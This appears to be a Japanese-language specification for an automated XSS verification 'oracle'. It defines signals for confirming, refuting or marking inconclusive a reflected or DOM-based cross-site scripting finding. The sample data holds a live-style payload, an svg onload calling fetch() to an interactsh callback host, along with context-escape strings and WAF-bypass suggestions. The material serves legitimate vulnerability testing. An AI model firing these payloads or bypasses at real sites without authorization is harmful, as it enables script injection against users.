---
type: xss
severity_cap: high
description: Cross-Site Scripting の機械的判定基準
---

# XSS Oracle

## 前提データ

```json
{
  "baseline": {
    "request": {"method": "GET", "url": "/search?q=hello"},
    "response": {"status": 200, "body": "<html>...Results for: hello...</html>", "content_type": "text/html"}
  },
  "canary_probe": {
    "canary_token": "nzxss7f3a9",
    "request": {"method": "GET", "url": "/search?q=nzxss7f3a9"},
    "response": {"status": 200, "body": "...Results for: nzxss7f3a9...", "content_type": "text/html"}
  },
  "payload_probe": {
    "payload": "<svg/onload=fetch('//oob.interactsh.com/nzxss7f3a9')>",
    "request": {"method": "GET", "url": "/search?q=%3Csvg%2Fonload%3Dfetch%28%27%2F%2Foob.interactsh.com%2Fnzxss7f3a9%27%29%3E"},
    "response": {"status": 200, "body": "...<svg/onload=fetch('//oob.interactsh.com/nzxss7f3a9')>..."}
  },
  "oob_check": {
    "interactsh_session": "nzxss7f3a9.interactsh.com",
    "callbacks_received": 0,
    "observation_window_seconds": 60
  }
}
```

## required_signals (全て true で confirmed)

### signal-a: canary_reflects_in_response
- **evaluator**: `body_grep`
- **criterion**: `canary_token IN canary_probe.response.body`
- **false_positive_guards**:
  - canary が baseline.response.body に存在しない (canary がターゲット固有)
  - content_type が `text/html` か `application/xhtml+xml` (JSON API は reflect しても non-exploitable)

### signal-b: payload_reflects_in_executable_context
- **evaluator**: `dom_sink` (静的 HTML parse)
- **criterion**: payload が以下のいずれかのコンテキストに reflect している:
  - **HTML body context** (between tags): `<svg onload=...>` or `<script>...</script>` が有効
  - **HTML attribute context**: 属性値内で `"onload=` or `javascript:` が脱出可能
  - **JavaScript context** (`<script>` 内): 文字列リテラルを脱出 (`';alert(1);//`)
  - **URL context** (`href`, `src`): `javascript:` スキーム受理
- **false_positive_guards**:
  - payload が `<pre>`, `<code>`, `<textarea>` 内にエスケープ済みで reflect されている場合は refuted
  - HTML entity エンコード済み (`&lt;svg&gt;`) なら refuted

### signal-c: oob_callback_received (OOB XSS の場合)
- **evaluator**: `oob_callback`
- **criterion**: `oob_check.callbacks_received >= 1` AND callback が canary_token を含む
- **false_positive_guards**:
  - callback の source IP が本番サービス提供者の IP レンジでないこと (crawler の誤検知排除)
  - 60 秒以内の受信

## refutation_signals

### signal-r1: payload_sanitized
- **evaluator**: `body_grep`
- **criterion**: payload が escape 済みで reflect:
  - `&lt;`, `&gt;`, `&quot;`, `&#x27;`, `&#39;` で置換されている
  - or 完全に除去されている (reflect しない)
- **追加条件**: 3 種の payload 変種 (svg, script, iframe) 全てで escape されていること

### signal-r2: csp_blocks_execution
- **evaluator**: `header_grep`
- **criterion**: レスポンスに `Content-Security-Policy: default-src 'self'; script-src 'self' ...` で inline/eval 禁止
- **false_positive_guards**: CSP に `unsafe-inline`, `unsafe-eval`, `*` が含まれていれば refutation にならない

### signal-r3: content_type_not_html
- **evaluator**: `header_grep`
- **criterion**: `content_type: application/json` or `text/plain` (X-Content-Type-Options: nosniff 付き)

## inconclusive_signals

### signal-i1: reflected_but_encoded_partially
- **criterion**: `<` は escape されるが `>` は通る、等の部分的 sanitization
- **推奨 refine**: 別 tag (`<img>`, `<svg>`, `<iframe>`), イベントハンドラ (`onpointerover`, `onfocus`) を試行

### signal-i2: dom_based_candidate
- **criterion**: server-side で reflect していないが JS で `location.hash`, `document.referrer` 等を参照
- **推奨 refine**: `#<svg onload=...>` のような fragment 埋め込み

### signal-i3: waf_blocking
- **criterion**: `<script>`, `onload`, `svg` が固定でフィルタされている
- **推奨 refine**: `<ScRiPt>`, Unicode homoglyph, HTML5 novel payload, polyglot

## PoC 生成ヒント

confirmed の場合、以下を PoC に含める:
- canary + payload の 2 リクエスト (canary で reflection 確認、payload で exploitation)
- HTML レスポンスから payload が含まれる行を抜粋
- 実行 context (body / attribute / script) の明示
- OOB callback ログ (あれば)
